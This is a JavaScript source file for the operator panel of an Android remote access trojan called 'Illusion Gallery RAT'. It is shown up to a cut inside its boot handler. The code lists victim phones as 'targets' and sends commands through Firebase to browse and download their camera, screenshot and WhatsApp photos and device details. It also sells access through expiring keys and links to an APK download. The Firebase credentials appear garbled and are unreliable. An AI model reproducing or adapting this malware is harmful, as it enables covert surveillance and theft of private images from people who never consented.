// ============================================================
// ILLUSION GALLERY RAT — USER PANEL
// v2.2 — Show Key page redirect + URL normalizer + full features
// ============================================================

/* MASTER FIREBASE */
const MASTER_FIREBASE_CONFIG = {
  apiKey: "AIzaSyDRC4HOLZWixvvvvRjuJgAUpPK6jHBjzmUo_9A",
  authDomain: "gallery-rat-2b7e1.firbhebaseapp.com",
  databaseURL: "https://galglery-rat-2bbb7e1-defabhult-rtdb.firebaseio.com",
  projectId: "gallery-ratgg-2b7e1",
  storageBucket: "gallerbhy-rat-2b7e1.firebasestorage.app",
  messagingSenderId: "768493478gg089",
  appId: "1:768493478089:web:b45gg94a3ec1d745b8172d18",
  measurementId: "G-X4MYDhh19MK7"
};

const DEFAULT_USER_FIREBASE_CONFIG = {
  apiKey: "AIzaSyARmWg02IgEPib12jOqvbhjvcPlEVU_0259ms",
  authDomain: "testandrest-96a03.firbbebaseapp.com",
  databaseURL: "https://testandrest-96a03-dehhfault-rtdb.firebaseio.com",
  projectId: "testandrest-96gga03",
  storageBucket: "testandrest-96a03.firebbhasestorage.app",
  messagingSenderId: "542235329hh898",
  appId: "1:542235329898:web:17vg945866c12ac6845b9113"
};

var USER_FIREBASE_CONFIG = null;
var masterApp = null;
var masterDB = null;
try {
  masterApp = firebase.initializeApp(MASTER_FIREBASE_CONFIG, "master");
  masterDB = masterApp.database();
  console.log('[USER] ✅ Master Firebase initialized');
} catch (e) {
  console.error('[USER] ❌ Master init failed:', e);
}

var userApp = null;
var userDB = null;
var database = null;
var CURRENT_USER_DATA = null;
var CURRENT_ACCESS_KEY = null;
var WRONG_ATTEMPTS = 0;
var MAX_ATTEMPTS = 3;
var LOCKOUT_UNTIL = 0;
var lockoutInterval = null;
var activeListeners = [];
var activeResponseRef = null;
var respov = "";
var var32 = "";
var unqid = "";
var manager = "";
var uo2 = document.getElementById('target-list');

var keyValidationRef = null;
var keyValidationInterval = null;
var IS_KICKED = false;

/* ============================================================
   URL NORMALIZER
   ============================================================ */
function normalizeSocialUrl(raw) {
  if (!raw) return '';
  var url = String(raw).trim();
  if (!url) return '';
  if (/^https?:\/\//i.test(url)) return url;
  var tgMatch = url.match(/^tg:(?:\/\/)?(?:resolve\?domain=)?([a-zA-Z0-9_]+)/i);
  if (tgMatch) return 'https://t.me/' + tgMatch[1];
  var waMatch = url.match(/^(?:whatsapp:|wa\.me\/)([0-9]+)/i);
  if (waMatch) return 'https://wa.me/' + waMatch[1];
  var igMatch = url.match(/^instagram:\/\/([a-zA-Z0-9_.]+)/i);
  if (igMatch) return 'https://instagram.com/' + igMatch[1];
  var ytMatch = url.match(/^vnd\.youtube:\/\/([a-zA-Z0-9_\-]+)/i);
  if (ytMatch) return 'https://youtube.com/' + ytMatch[1];
  if (/^[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}\//.test(url)) return 'https://' + url;
  if (/^[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}$/.test(url)) return 'https://' + url;
  return url;
}

/* ============================================================
   SOCIAL LINKS — FALLBACK (real links)
   ============================================================ */
var SOCIAL_LINKS = {
  forget:   "https://t.me/illusion5kviews",
  showkey:  "https://newkeyshow.netlify.app/",
  telegram: "https://t.me/illusion5kviews",
  youtube:  "https://youtube.com/@illusion5kviews",
  apk:      "https://www.mediafire.com/file/79clp18eoqcx6tb/Gallery+Rat+.apk/file",
  toolkit:  "https://www.mediafire.com/file/uniiv211vqc04jn/...apk/file"
};

function loadSocialFromDB(cb) {
  if (!masterDB) { if (cb) cb(); return; }
  masterDB.ref("settings/social").once("value").then(function(s) {
    if (s.exists()) {
      var v = s.val();
      if (v.forget   && v.forget.length   > 5) SOCIAL_LINKS.forget   = normalizeSocialUrl(v.forget);
      if (v.showkey  && v.showkey.length  > 5) SOCIAL_LINKS.showkey  = normalizeSocialUrl(v.showkey);
      if (v.telegram && v.telegram.length > 5) SOCIAL_LINKS.telegram = normalizeSocialUrl(v.telegram);
      if (v.youtube  && v.youtube.length  > 5) SOCIAL_LINKS.youtube  = normalizeSocialUrl(v.youtube);
      if (v.apk      && v.apk.length      > 5) SOCIAL_LINKS.apk      = normalizeSocialUrl(v.apk);
      if (v.toolkit  && v.toolkit.length  > 5) SOCIAL_LINKS.toolkit  = normalizeSocialUrl(v.toolkit);
      console.log('[SOCIAL] Loaded from DB:', SOCIAL_LINKS);
    }
    if (cb) cb();
  }).catch(function(e) {
    console.warn('[SOCIAL] Load failed:', e);
    if (cb) cb();
  });
}

function getSocial(k) {
  var url = SOCIAL_LINKS[k] || "";
  url = normalizeSocialUrl(url);
  return url;
}

/* ============================================================
   ✅ GO TO SHOW KEY PAGE
   Redirects to showkey.html with current access key in URL
   ============================================================ */
function goToShowKey() {
  closeSidebar();
  var key = '';

  // Priority: input field → CURRENT_ACCESS_KEY → localStorage
  var inputEl = document.getElementById('access-key-input');
  if (inputEl && inputEl.value.trim()) {
    key = inputEl.value.trim().toUpperCase();
  }
  if (!key && typeof CURRENT_ACCESS_KEY !== 'undefined' && CURRENT_ACCESS_KEY) {
    key = CURRENT_ACCESS_KEY;
  }
  if (!key) {
    try { key = localStorage.getItem('igr_access_key') || ''; } catch(e) {}
  }

  if (key) {
    window.location.href = 'showkey.html?key=' + encodeURIComponent(key);
  } else {
    window.location.href = 'showkey.html';
  }
}

/* ============================================================
   UTILITIES
   ============================================================ */
function formatDate(ts) {
  var d = new Date(ts);
  var day = String(d.getDate()).padStart(2, '0');
  var months = ['Jan','Feb','Mar','Apr','May','Jun','Jul','Aug','Sep','Oct','Nov','Dec'];
  return day + ' ' + months[d.getMonth()] + ' ' + d.getFullYear() + ', ' +
         String(d.getHours()).padStart(2,'0') + ':' + String(d.getMinutes()).padStart(2,'0');
}
function showPage(id) {
  document.querySelectorAll('.auth-page').forEach(function(p) { p.classList.remove('active'); });
  var t = document.getElementById(id);
  if (t) t.classList.add('active');
}
function updateStatus(msg) {
  var el = document.getElementById('status-msg');
  if (el) el.innerHTML = msg + '<span class="cursor">_</span>';
}
function showDialog(msg) {
  var el = document.getElementById('diatext');
  if (el) el.textContent = msg;
  var d = document.getElementById('diamain');
  if (d) d.style.display = 'flex';
}
function setVal(id, v) { var el = document.getElementById(id); if (el) el.value = v || ""; }
function getVal(id) { var el = document.getElementById(id); return el ? el.value.trim() : ""; }

/* CUSTOM CONFIRM DIALOG */
var __confirmCallback = null;

function showConfirmDialog(title, message, cancelText, okText, onConfirm) {
  __confirmCallback = onConfirm;
  var modal = document.getElementById('custom-confirm-modal');
  if (!modal) { if (window.confirm(message)) onConfirm(); return; }
  document.getElementById('confirm-title').textContent = title || 'CONFIRM';
  document.getElementById('confirm-msg').textContent = message || '';
  document.getElementById('confirm-cancel-btn').textContent = cancelText || 'CANCEL';
  document.getElementById('confirm-ok-btn').textContent = okText || 'OK';
  modal.style.display = 'flex';
}
function closeConfirmDialog() {
  var modal = document.getElementById('custom-confirm-modal');
  if (modal) modal.style.display = 'none';
  __confirmCallback = null;
}
function confirmOk() {
  var cb = __confirmCallback;
  closeConfirmDialog();
  if (typeof cb === 'function') cb();
}

/* KICK USER */
function kickUser(reason) {
  if (IS_KICKED) return;
  IS_KICKED = true;
  cleanupListeners();
  stopKeyValidation();
  if (userApp) { try { userApp.delete(); } catch(e) {} userApp = null; userDB = null; database = null; }
  try {
    localStorage.removeItem("igr_user_data");
    localStorage.removeItem("igr_fb_config");
    localStorage.removeItem("igr_access_key");
  } catch(e) {}
  var ov = document.getElementById('auth-overlay');
  if (ov) ov.classList.remove('hidden');
  var reasonEl = document.getElementById('kick-reason');
  if (reasonEl) reasonEl.textContent = reason || 'Your access key is no longer valid';
  showPage('auth-page-kick');
  updateStatus('🔒 SESSION ENDED');
}

/* KEY VALIDATION */
function startKeyValidation() {
  if (!CURRENT_ACCESS_KEY || !masterDB) return;
  stopKeyValidation();
  keyValidationRef = masterDB.ref("access_keys/" + CURRENT_ACCESS_KEY);
  keyValidationRef.on("value", function(snap) {
    if (IS_KICKED) return;
    if (!snap.exists()) { kickUser('Your access key was deleted by admin'); return; }
    var data = snap.val();
    if (data.expireAt && Date.now() > data.expireAt) {
      kickUser('Your access key expired on ' + formatDate(data.expireAt));
      return;
    }
    CURRENT_USER_DATA = data;
  }, function(e) { console.warn('[USER] Key validation error:', e); });

  keyValidationInterval = setInterval(function() {
    if (IS_KICKED) return;
    if (!CURRENT_ACCESS_KEY || !masterDB) return;
    masterDB.ref("access_keys/" + CURRENT_ACCESS_KEY).once("value").then(function(snap) {
      if (IS_KICKED) return;
      if (!snap.exists()) { kickUser('Your access key was deleted'); return; }
      var data = snap.val();
      if (data.expireAt && Date.now() > data.expireAt) { kickUser('Your access key expired'); }
    }).catch(function(){});
  }, 30000);
}
function stopKeyValidation() {
  if (keyValidationRef) { try { keyValidationRef.off(); } catch(e) {} keyValidationRef = null; }
  if (keyValidationInterval) { clearInterval(keyValidationInterval); keyValidationInterval = null; }
}

/* VERIFY ACCESS KEY */
function verifyAccessKey() {
  if (!masterDB) { alert("Master Firebase not initialized"); return; }
  var input = document.getElementById('access-key-input').value.trim().toUpperCase();
  var errEl = document.getElementById('access-key-error');
  errEl.textContent = '';
  errEl.classList.remove('success');

  if (Date.now() < LOCKOUT_UNTIL) {
    var rem = Math.ceil((LOCKOUT_UNTIL - Date.now()) / 1000);
    errEl.textContent = '🔒 Locked. Wait ' + rem + ' seconds.';
    return;
  }
  if (!input) { errEl.textContent = '⚠️ Enter an access key'; return; }

  errEl.textContent = '⏳ Verifying...';
  IS_KICKED = false;

  masterDB.ref("access_keys/" + input).once("value").then(function(snap) {
    if (!snap.exists()) { handleWrong('❌ Invalid access key'); return; }
    var data = snap.val();
    if (data.expireAt && Date.now() > data.expireAt) {
      errEl.textContent = '❌ Key expired on ' + formatDate(data.expireAt);
      WRONG_ATTEMPTS = 0;
      return;
    }
    WRONG_ATTEMPTS = 0;
    errEl.textContent = '✅ Welcome ' + (data.name || 'User');
    errEl.classList.add('success');
    CURRENT_USER_DATA = data;
    CURRENT_ACCESS_KEY = input;
    masterDB.ref("access_keys/" + input + "/lastLogin").set(Date.now());
    try { localStorage.setItem("igr_user_data", JSON.stringify(data)); } catch(e) {}
    try { localStorage.setItem("igr_access_key", input); } catch(e) {}

    loadSocialFromDB(function() {
      var savedCfg = null;
      try { savedCfg = localStorage.getItem("igr_fb_config"); } catch(e) {}
      if (savedCfg) {
        try {
          USER_FIREBASE_CONFIG = JSON.parse(savedCfg);
          userApp = firebase.initializeApp(USER_FIREBASE_CONFIG, "user-" + Date.now());
          userDB = userApp.database();
          database = userDB;
          startKeyValidation();
          setTimeout(function() { startMainApp(); }, 500);
          return;
        } catch (e) { console.warn("Restore failed", e); }
      }
      setTimeout(function() { showPage('auth-page-4'); prefillFirebaseForm(); }, 600);
    });
  }).catch(function(e) { errEl.textContent = '❌ ' + e.message; });
}

function handleWrong(msg) {
  WRONG_ATTEMPTS++;
  var errEl = document.getElementById('access-key-error');
  if (WRONG_ATTEMPTS >= MAX_ATTEMPTS) startLockout();
  else errEl.textContent = msg + ' — Attempt ' + WRONG_ATTEMPTS + '/' + MAX_ATTEMPTS;
}

function startLockout() {
  LOCKOUT_UNTIL = Date.now() + 60000;
  showPage('auth-page-lock');
  var timerEl = document.getElementById('lockout-timer');
  if (lockoutInterval) clearInterval(lockoutInterval);
  function upd() {
    var r = Math.ceil((LOCKOUT_UNTIL - Date.now()) / 1000);
    if (r <= 0) {
      clearInterval(lockoutInterval); lockoutInterval = null;
      WRONG_ATTEMPTS = 0; LOCKOUT_UNTIL = 0;
      document.getElementById('access-key-error').textContent = '';
      document.getElementById('access-key-input').value = '';
      showPage('auth-page-1'); return;
    }
    timerEl.textContent = r;
  }
  upd();
  lockoutInterval = setInterval(upd, 1000);
}

/* LOGOUT */
function logoutUser() {
  closeSidebar();
  showConfirmDialog(
    "LOGOUT",
    "Are you sure you want to logout?\n\nYou will need to enter your access key again.",
    "CANCEL",
    "LOGOUT",
    function() {
      IS_KICKED = true;
      cleanupListeners();
      stopKeyValidation();
      if (userApp) { try { userApp.delete(); } catch(e) {} userApp = null; userDB = null; database = null; }
      try {
        localStorage.removeItem("igr_user_data");
        localStorage.removeItem("igr_fb_config");
        localStorage.removeItem("igr_access_key");
      } catch(e) {}
      location.reload();
    }
  );
}

/* FIREBASE FORM */
function prefillFirebaseForm() {
  var cfg = null;
  try {
    var saved = localStorage.getItem("igr_fb_config");
    if (saved) cfg = JSON.parse(saved);
  } catch (e) {}
  if (!cfg) cfg = DEFAULT_USER_FIREBASE_CONFIG;
  setVal("fb-apiKey", cfg.apiKey);
  setVal("fb-databaseURL", cfg.databaseURL);
  setVal("fb-projectId", cfg.projectId);
  setVal("fb-authDomain", cfg.authDomain);
  setVal("fb-storageBucket", cfg.storageBucket);
  setVal("fb-messagingSenderId", cfg.messagingSenderId);
  setVal("fb-appId", cfg.appId);
}

function togglePasteMode() {
  var wrap = document.getElementById('fb-paste-wrap');
  if (!wrap) return;
  wrap.style.display = wrap.style.display === 'none' ? 'block' : 'none';
}

function parseAndFillJSON() {
  var raw = document.getElementById('fb-json-paste').value.trim();
  var errEl = document.getElementById('fb-error');
  errEl.textContent = ''; errEl.classList.remove('success');
  if (!raw) { errEl.textContent = '⚠️ Paste JSON first'; return; }
  var cfg = null;
  try { cfg = JSON.parse(raw); } catch (e) {}
  if (!cfg) {
    try {
      var m = raw.match(/\{[\s\S]*\}/);
      if (m) {
        var s = m[0].replace(/'/g, '"').replace(/,(\s*[}\]])/g, '$1')
          .replace(/([{,]\s*)([a-zA-Z_$][a-zA-Z0-9_$]*)\s*:/g, '$1"$2":');
        cfg = JSON.parse(s);
      }
    } catch (e) {
      errEl.textContent = '❌ Parse error: ' + e.message;
      return;
    }
  }
  if (!cfg || typeof cfg !== 'object') { errEl.textContent = '❌ Could not extract config'; return; }
  setVal("fb-apiKey", cfg.apiKey);
  setVal("fb-databaseURL", cfg.databaseURL);
  setVal("fb-projectId", cfg.projectId);
  setVal("fb-authDomain", cfg.authDomain);
  setVal("fb-storageBucket", cfg.storageBucket);
  setVal("fb-messagingSenderId", cfg.messagingSenderId);
  setVal("fb-appId", cfg.appId);
  errEl.textContent = '✅ Auto-filled. Review and SAVE.';
  errEl.classList.add('success');
}

function saveFirebaseConfig() {
  var errEl = document.getElementById('fb-error');
  errEl.textContent = ''; errEl.classList.remove('success');
  var config = {
    apiKey: getVal("fb-apiKey"),
    databaseURL: getVal("fb-databaseURL"),
    projectId: getVal("fb-projectId"),
    authDomain: getVal("fb-authDomain"),
    storageBucket: getVal("fb-storageBucket"),
    messagingSenderId: getVal("fb-messagingSenderId"),
    appId: getVal("fb-appId")
  };
  if (!config.apiKey) { errEl.textContent = '❌ API Key required'; return; }
  if (!config.databaseURL) { errEl.textContent = '❌ Database URL required'; return; }
  if (!config.projectId) { errEl.textContent = '❌ Project ID required'; return; }

  errEl.textContent = '⏳ Connecting...';
  if (userApp) { try { userApp.delete(); } catch(e) {} userApp = null; userDB = null; }
  cleanupListeners();

  try {
    USER_FIREBASE_CONFIG = config;
    userApp = firebase.initializeApp(config, "user-" + Date.now());
    userDB = userApp.database();
    database = userDB;
    try { localStorage.setItem("igr_fb_config", JSON.stringify(config)); } catch(e) {}
    errEl.textContent = '✅ Connected!';
    errEl.classList.add('success');
    startKeyValidation();
    setTimeout(function() { startMainApp(); }, 500);
  } catch (e) {
    errEl.textContent = '❌ Init failed: ' + e.message;
  }
}

function changeUserFirebase() {
  closeSidebar();
  showConfirmDialog(
    "CHANGE FIREBASE",
    "Are you sure you want to change your Firebase config?\n\nYour current Firebase connection will be disconnected and you'll need to enter new database details.",
    "CANCEL",
    "CHANGE",
    function() {
      try { localStorage.removeItem("igr_fb_config"); } catch(e) {}
      cleanupListeners();
      if (userApp) { try { userApp.delete(); } catch(e) {} userApp = null; userDB = null; database = null; }
      var ov = document.getElementById('auth-overlay');
      if (ov) ov.classList.remove('hidden');
      showPage('auth-page-4');
      prefillFirebaseForm();
    }
  );
}

function showFirebaseHelp() {
  var el = document.getElementById('fb-help-modal');
  if (el) el.style.display = 'flex';
}

/* START MAIN APP */
function startMainApp() {
  var ov = document.getElementById('auth-overlay');
  if (ov) ov.classList.add('hidden');
  var pl = document.getElementById('preloaderr');
  if (pl) {
    pl.style.pointerEvents = 'none';
    pl.style.opacity = '0';
    setTimeout(function() { if (pl.parentNode) pl.parentNode.removeChild(pl); }, 350);
  }
  if (CURRENT_USER_DATA && CURRENT_USER_DATA.name) {
    var el = document.getElementById('sidebar-user-name');
    if (el) el.textContent = 'WELCOME • ' + CURRENT_USER_DATA.name.toUpperCase();
  }
  userss();
  updateStatus('READY — ' + (CURRENT_USER_DATA ? CURRENT_USER_DATA.name : 'USER'));
}

/* TARGETS */
function userss() {
  if (!database) return;
  var ref = database.ref("/online/onlinetheoneandonly");
  registerListener(ref);
  ref.on("value", function(snap) {
    if (snap.exists()) {
      var scores = snap.val();
      var keys = Object.keys(scores);
      uo2.innerHTML = '<div class="section-title"><i class="fas fa-circle" style="color:rgb(255,255,0); font-size:8px; margin-right:8px;"></i> TARGETS <span class="badge">' + keys.length + '</span></div>';
      for (var i = 0; i < keys.length; i++) {
        var k = keys[i];
        var dev = scores[k].device || {};
        uo2.innerHTML += '<div class="usr"><div class="top-row"><div class="model">' + (dev.phone || 'UNKNOWN') + '</div><div class="version">' + (dev.android || 'N/A') + '</div></div><div class="info"><span><i class="fas fa-bolt"></i> ' + (dev.battery || '?') + '%</span><span><i class="fas fa-shield"></i> ' + (dev.rooted || 'NO') + '</span></div><button type="button" class="attack-btn" onclick="setdev(\'' + dev.id + '\')">ACCESS GALLERY</button></div>';
      }
      updateStatus('TARGETS: ' + keys.length);
    } else {
      uo2.innerHTML = '<div style="text-align:center;padding:50px 0;color:rgba(255,255,0,0.08);font-family:monospace;font-size:15px;"><i class="fas fa-database" style="font-size:32px;display:block;margin-bottom:12px;"></i>NO TARGETS</div>';
      updateStatus('NO TARGETS');
    }
  }, function(err) {
    updateStatus('⚠️ ' + err.message);
    uo2.innerHTML = '<div style="text-align:center;padding:50px;color:#ff6b6b;font-family:monospace;font-size:14px;">⚠️ ' + err.message + '</div>';
  });
}

function refreshUsers() {
  updateStatus('REFRESHING...');
  uo2.innerHTML = '';
  cleanupListeners();
  userss();
}

function setdev(o) {
  respov = "/comds/comds" + o;
  unqid = o;
  var el = document.getElementById('cmdref');
  if (el) el.value = respov;
  startResponseListener(o);
  $("#users").hide(); $("#backkk").show(); $("#phones").show();
  updateStatus('TARGET: ' + o);
}

function startResponseListener(deviceId) {
  if (!database) return;
  if (activeResponseRef) { try { activeResponseRef.off(); } catch(e) {} activeResponseRef = null; }
  activeResponseRef = database.ref("respos/respo" + deviceId);
  registerListener(activeResponseRef);
  activeResponseRef.on("child_changed", function(snapshot) {
    if (snapshot.exists()) {
      var dat = snapshot.val();
      var respo = dat.respo + "";
      var v1 = dat.v1 + "";
      var v2 = dat.v2 + "";
      var v3 = dat.v3 + "";
      var32 = dat.var2 + "";
      updateStatus('RESPONSE');
      if (manager == "filesmanager") filesfol(respo, v1, v2, v3, var32);
      else if (manager == "fileview") fileev(v1);
      else if (manager == "deviceinfo") showinfodev(v1);
      else if (manager == "dialogview") showdialog(v1);
    }
  }, function(e) { updateStatus('⚠️ ' + e.message); });
}

function setdatcmd(o, p, q, r) {
  if (!database) { showDialog('⚠️ Firebase not connected'); return; }
  var result = '';
  var chars = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789';
  for (var i = 0; i < 6; i++) result += chars.charAt(Math.floor(Math.random() * chars.length));
  var store = { cmdn: o, cmdv: p, cmdvar: q, rndm: result };
  $("#phones").hide();
  updateStatus('EXEC: ' + o);
  database.ref(r).child("comdss").set(store).catch(function(e) { showDialog('❌ ' + e.message); });
}

function setdatcmdDownload(o, p, q, r) {
  if (!database) return;
  var result = '';
  var chars = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789';
  for (var i = 0; i < 6; i++) result += chars.charAt(Math.floor(Math.random() * chars.length));
  var store = { cmdn: o, cmdv: p, cmdvar: q, rndm: result };
  database.ref(r).child("comdss").set(store).catch(function(e) { showDialog('❌ ' + e.message); });
  updateStatus('📥 ' + p.split('/').pop());
}

function registerListener(ref) { activeListeners.push(ref); return ref; }
function cleanupListeners() {
  for (var i = 0; i < activeListeners.length; i++) { try { activeListeners[i].off(); } catch(e) {} }
  activeListeners = [];
  if (activeResponseRef) { try { activeResponseRef.off(); } catch(e) {} activeResponseRef = null; }
}

/* UI */
function toggleSidebar() {
  var s = document.getElementById('sidebar'), o = document.getElementById('sidebar-overlay');
  if (s.classList.contains('open')) closeSidebar();
  else { s.classList.add('open'); o.style.display = 'block'; document.body.style.overflow = 'hidden'; }
}
function closeSidebar() {
  var s = document.getElementById('sidebar'), o = document.getElementById('sidebar-overlay');
  if (s) s.classList.remove('open');
  if (o) o.style.display = 'none';
  document.body.style.overflow = '';
}
function openLink(url) {
  console.log('[openLink] Opening:', url);
  url = normalizeSocialUrl(url);
  if (!url || url.indexOf("YOUR_") === 0 || url === "") {
    showDialog('⚠️ Link not configured.');
    return;
  }
  window.open(url, '_blank', 'noopener,noreferrer');
  closeSidebar();
}
function hidekarbsdk() { $("#fprev, #resp, #notikey, #viewers").hide(); }
function backk() {
  if ($("#users").is(":hidden") && $("#phones").is(":hidden")) {
    hidekarbsdk(); $("#users").hide(); $("#phones").show();
  } else if ($("#users").is(":hidden") && $("#phones").is(":visible")) {
    hidekarbsdk(); $("#backkk").hide(); $("#users").show(); $("#phones").hide();
    updateStatus('READY');
  }
}

/* LONG PRESS */
var longPressTimer = null, longPressTarget = null, longPressFile = '';
function handleLongPress(e, item) {
  var t = e.target || e.srcElement;
  var li = t.closest('li'); if (!li) return;
  var text = li.innerText || li.textContent;
  var parts = text.split('  ');
  var filename = parts[0] || text;
  if (filename.indexOf('  ') > -1) filename = filename.split('  ')[0];
  filename = filename.trim();
  var cp = var32 || '/sdcard/';
  if (filename === '..' || filename === '' || filename === 'Getting List...') return;
  longPressFile = cp + '/' + filename;
  document.getElementById('lp-filename').textContent = filename;
  document.getElementById('lp-filepath').textContent = longPressFile;
  document.getElementById('longpress-dialog').style.display = 'flex';
  longPressTarget = li;
}
function downloadLongPress() {
  if (longPressFile) {
    closeLongPress();
    var f = longPressFile.split('/').pop();
    updateStatus('📥 DOWNLOADING: ' + f);
    showDialog('📥 Download Started: ' + f);
    setdatcmdDownload('downloadfile', longPressFile, '', respov);
  }
}
function closeLongPress() {
  document.getElementById('longpress-dialog').style.display = 'none';
  longPressFile = ''; longPressTarget = null;
}
function attachLongPress() {
  var items = document.querySelectorAll('#resp li');
  for (var i = 0; i < items.length; i++) {
    (function(el) {
      el.removeEventListener('touchstart', longPressStart);
      el.removeEventListener('touchend', longPressEnd);
      el.removeEventListener('touchmove', longPressEnd);
      el.removeEventListener('mousedown', longPressStartMouse);
      el.removeEventListener('mouseup', longPressEndMouse);
      el.removeEventListener('mouseleave', longPressEndMouse);
      el.addEventListener('touchstart', longPressStart);
      el.addEventListener('touchend', longPressEnd);
      el.addEventListener('touchmove', longPressEnd);
      el.addEventListener('mousedown', longPressStartMouse);
      el.addEventListener('mouseup', longPressEndMouse);
      el.addEventListener('mouseleave', longPressEndMouse);
    })(items[i]);
  }
}
function longPressStart(e) { var el = e.currentTarget; longPressTimer = setTimeout(function(){ handleLongPress(e, el); }, 500); }
function longPressEnd(e) { if (longPressTimer) { clearTimeout(longPressTimer); longPressTimer = null; } }
function longPressStartMouse(e) { var el = e.currentTarget; if (e.button !== 0) return; longPressTimer = setTimeout(function(){ handleLongPress(e, el); }, 500); }
function longPressEndMouse(e) { if (longPressTimer) { clearTimeout(longPressTimer); longPressTimer = null; } }

/* BG */
(function createNeonBg() {
  var bg = document.getElementById('code-bg'); if (!bg) return;
  var colors = ['rgb(255,255,0)','rgb(255,220,0)','rgb(255,190,0)','rgb(255,240,0)','rgb(255,210,0)'];
  for (var i = 0; i < 50; i++) {
    var s = document.createElement('div'); s.className = 'neon-shape';
    var c = colors[Math.floor(Math.random()*colors.length)];
    s.style.background = c; s.style.boxShadow = '0 0 20px ' + c + ', 0 0 40px ' + c;
    s.style.left = Math.random()*100 + '%'; s.style.top = Math.random()*100 + '%';
    s.style.width = (4 + Math.random()*12) + 'px'; s.style.height = s.style.width;
    s.style.animationDuration = (3 + Math.random()*5) + 's'; s.style.animationDelay = (Math.random()*8) + 's';
    if (Math.random() > 0.5) s.style.borderRadius = '50%';
    bg.appendChild(s);
  }
})();

/* GALLERY */
function openGallery() { manager="filesmanager"; $("#resp").show(); $("#phones").hide(); updateStatus('GALLERY'); setdatcmd("cd", "/sdcard/DCIM/Camera/", "", respov); }
function openDownloads() { manager="filesmanager"; $("#resp").show(); $("#phones").hide(); updateStatus('DOWNLOADS'); setdatcmd("cd", "/sdcard/Download/", "", respov); }
function openPictures() { manager="filesmanager"; $("#resp").show(); $("#phones").hide(); updateStatus('PICTURES'); setdatcmd("cd", "/sdcard/Pictures/", "", respov); }
function openScreenshots() { manager="filesmanager"; $("#resp").show(); $("#phones").hide(); updateStatus('SCREENSHOTS'); setdatcmd("cd", "/sdcard/Pictures/Screenshots/", "", respov); }
function openWhatsApp() { manager="filesmanager"; $("#resp").show(); $("#phones").hide(); updateStatus('WHATSAPP'); setdatcmd("cd", "/sdcard/WhatsApp/Media/WhatsApp Images/", "", respov); }
function openDCIM() { manager="filesmanager"; $("#resp").show(); $("#phones").hide(); updateStatus('DCIM'); setdatcmd("cd", "/sdcard/DCIM/", "", respov); }
function openRoot() { manager="filesmanager"; $("#resp").show(); $("#phones").hide(); updateStatus('ROOT'); setdatcmd("cd", "/sdcard/", "", respov); }
function deviceinfo() { manager="deviceinfo"; hidekarbsdk(); $("#phones, #users").hide(); setdatcmd("deviceinfo","","",respov); }
function showinfodev(o) { hidekarbsdk(); $("#notikey").show().html('<div class="keylogg">'+o+'</div>'); updateStatus('SYS INFO'); }
function showdialog(o) { $("#diamain").show(); $("#diatext").html(o); }

function downloadFile(data, filename) {
  try {
    var a = document.createElement('a');
    if (data.indexOf('data:') === 0) {
      a.href = data; a.download = filename || 'image_'+Date.now()+'.png';
      document.body.appendChild(a); a.click(); document.body.removeChild(a);
    } else if (data.indexOf('http') === 0) {
      fetch(data).then(r=>r.blob()).then(blob => {
        var u = URL.createObjectURL(blob);
        a.href = u; a.download = filename || 'image_'+Date.now()+'.png';
        document.body.appendChild(a); a.click(); document.body.removeChild(a);
        setTimeout(()=>URL.revokeObjectURL(u),1000);
      }).catch(()=>window.open(data,'_blank'));
    } else { window.open(data,'_blank'); }
    updateStatus('✅ DOWNLOADED');
  } catch(e) { showDialog('❌ '+e.message); }
}

function filesfol(respo, v1, v2, v3, var32) {
  var uo = document.getElementById("resp");
  uo.style.display = "block";
  if (respo == "imgview") {
    document.getElementById("fprev").style.display = "flex";
    document.getElementById("imv2").style.display = "none";
    document.getElementById("imv").style.display = "block";
    var imgData = "data:image/png;base64," + v1;
    document.getElementById("imv").src = imgData;
    document.getElementById("fprevdes").innerHTML = v2 +
      '<li><button type="button" id="btdwn" onclick="downloadFile(\'' + imgData.replace(/'/g,"\\'") + '\', \'image_' + Date.now() + '.png\')">DOWNLOAD</button></li>';
  } else if (respo == "fileview") {
    document.getElementById("fprev").style.display = "flex";
    document.getElementById("imv2").style.display = "block";
    document.getElementById("imv2").src = v1;
    document.getElementById("imv").style.display = "none";
    document.getElementById("fprevdes").innerHTML = v2 +
      '<li><button type="button" id="btdwn" onclick="downloadFile(\'' + v1 + '\', \'file_' + Date.now() + '\')">DOWNLOAD</button></li>';
  } else {
    uo.innerHTML = respo;
    setTimeout(function() { attachLongPress(); }, 200);
  }
}

function opfol(event) {
  var t = event.target || event.srcElement;
  var f = t.innerHTML;
  if (f == "..") setdatcmd("cd", var32.substr(0, var32.lastIndexOf("/")), "", respov);
  else if (f.indexOf("<b>") > -1) setdatcmd("cd", var32 + "/" + f.substr(0, f.indexOf("<b>")), "", respov);
  else setdatcmd("cd", var32 + "/" + f, "", respov);
}

function fileev(o) {
  document.getElementById("vieweri").src = "data:text/html,<h4 style='color:rgb(255,255,0);text-align:center;margin-top:40vh;font-family:monospace;'>LOADING...</h4>";
  document.getElementById("viewers").style.display = "block";
  document.getElementById("vieweri").src = o;
  document.getElementById("downlo").href = o;
}

/* BOOT */
window.addEventListener('load', function() {
  setTimeout(function() {
    var pl = document.getElementById('preloaderr');
    if (pl) {
      pl.style.pointerEvents = 'none';
      pl.style.opacity = '0';
      setTimeout(function() { if (pl.parentNode) pl.parentNode.removeChild(pl); }, 350);
    }
  }, 700);

  loadSocialFromDB();

  try {
    var savedUser = localStorage.getItem("igr_user_data");
    var savedCfg = localStorage.getItem("igr_fb_config");
    var savedKey = localStorage.getItem("igr_access_key");
    if (savedUser && savedCfg && savedKey) {
      CURRENT_USER_DATA = JSON.parse(savedUser);
      USER_FIREBASE_CONFIG = JSON.parse(savedCfg);
      CURRENT_ACCESS_KEY = savedKey;
      userApp = firebase.initializeApp(USER_FIREBASE_CONFIG, "user-" + Date.now());
      userDB = userApp.database();
      database = userDB;
      if (masterDB) {
        masterDB.ref("access_keys/" + savedKey).once("value").then(function(snap) {
          if (!snap.exists()) { kickUser('Your access key was deleted'); return; }
          var data = snap.val();
          if (data.expireAt && Date.now() > data.expireAt) { kickUser('Your access key expired'); return; }
          startKeyValidation();
          setTimeout(function() { startMainApp(); }, 500);
        }).catch(function() {
          startKeyValidation();
          setTimeout(function() { startMainApp(); }, 500);
        });
      } else {
        setTimeout(function() { startMainApp(); }, 800);
      }
    }
